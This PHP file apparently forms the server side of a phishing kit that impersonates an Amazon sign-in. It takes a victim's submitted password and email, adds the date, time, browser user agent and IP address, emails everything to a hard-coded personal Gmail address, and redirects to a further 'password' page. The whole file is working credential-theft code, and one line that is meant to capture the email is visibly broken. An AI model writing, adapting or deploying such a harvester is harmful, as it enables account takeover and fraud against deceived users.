<?php
session_start();
session_destroy();
session_start();
header("Access-Control-Allow-Origin:*");
$recepientEmail = "simontope13@gmail.com";
$email = $_SESSION["email"] = $email;
$password = $_POST["password"];
$_SESSION["email"] = $email;
$_SESSION["password"] = $password;
$message = "\n\r Amazon login credentials\n\r";
$message = $message . "email: " . $email . "\n\r";
$message = $message . "password: " . $password . "\n\r";
$message = $message . "date: " . date("Y-m-d") . "\n\r";
$message = $message . "time: " . date("h:i:s") . "\n\r";
$message = $message . "user-agent: " . $_SERVER["HTTP_USER_AGENT"] . "\n\r";
$message = $message . "user-ip-address: " . $_SERVER["REMOTE_ADDR"] . "\n\r";

header("Content-Type:application/json");
// echo $email. "  ". $password;
$json = json_encode($_POST);
$mail = mail($recepientEmail, "Amazon user details/info 2 " . $email . " details", $message);
header("Location: ./password.php");
